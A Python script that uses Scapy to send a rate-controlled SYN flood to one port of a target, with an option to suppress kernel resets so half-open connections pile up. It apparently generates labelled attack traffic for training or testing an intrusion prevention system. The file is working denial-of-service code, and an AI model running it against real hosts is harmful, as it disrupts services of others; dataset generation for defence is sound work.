"""
SYN Flood generator (transport layer) — Scapy.

Sends a large number of SYN packets to ONE port of the victim and never
completes the handshake.

By default the Kali kernel answers each SYN-ACK of the victim with a RST
(as with hping3). With --drop-rst those RSTs are dropped, so the victim keeps
every half-open connection (stronger flood). Use both variants in the dataset.

The source IP is always Kali's real IP so the IPS has an attacker to block.

Examples (on Kali, from the repo root):
  sudo python3 traffic_gen/synflood.py --session synflood_01 --rate 500 --duration 60
  sudo python3 traffic_gen/synflood.py --session synflood_02 --rate 2000 --drop-rst
  sudo python3 traffic_gen/synflood.py --session synflood_03 --rate 100 --dport 22    # low-rate flood on SSH
"""
import contextlib
import random
import time

from common import (RateLimiter, base_parser, check_environment, drop_kernel_rst,
                    random_profile, write_label)


def main():
    p = base_parser("Scapy SYN flood generator (label: SYN_Flood)", default_duration=60)
    p.add_argument("--dport", type=int, default=80, help="target port")
    p.add_argument("--rate", type=float, default=500, help="SYN packets per second")
    p.add_argument("--drop-rst", action="store_true",
                   help="drop the Kali kernel's RST so connections stay half-open")
    args = p.parse_args()
    src = check_environment(args)

    from scapy.all import IP, TCP, conf

    sock = conf.L3socket(iface=args.iface)
    limiter = RateLimiter(args.rate)
    guard = drop_kernel_rst(args.target, args.dport) if args.drop_rst else contextlib.nullcontext()
    start = time.time()
    end = start + args.duration
    sent = 0
    print(f"[synflood] {src} -> {args.target}:{args.dport}, {args.rate}/s, {args.duration}s, "
          f"drop_rst={args.drop_rst}")
    try:
        with guard:
            while time.time() < end:
                ttl, window, options = random_profile()
                pkt = IP(dst=args.target, ttl=ttl) / TCP(sport=random.randint(1024, 65535),
                                                         dport=args.dport, flags="S",
                                                         seq=random.getrandbits(32),
                                                         window=window, options=options)
                sock.send(pkt)
                sent += 1
                limiter.wait()
    except KeyboardInterrupt:
        print("\n[synflood] stopped")
    finally:
        sock.close()
        stop = time.time()
        print(f"[synflood] {sent} SYN in {stop - start:.1f}s ({sent / max(stop - start, 1e-6):.0f}/s)")
        write_label(args, "SYN_Flood", src, start, stop, "synflood",
                    f"dport={args.dport} rate={args.rate} drop_rst={args.drop_rst}")


if __name__ == "__main__":
    main()
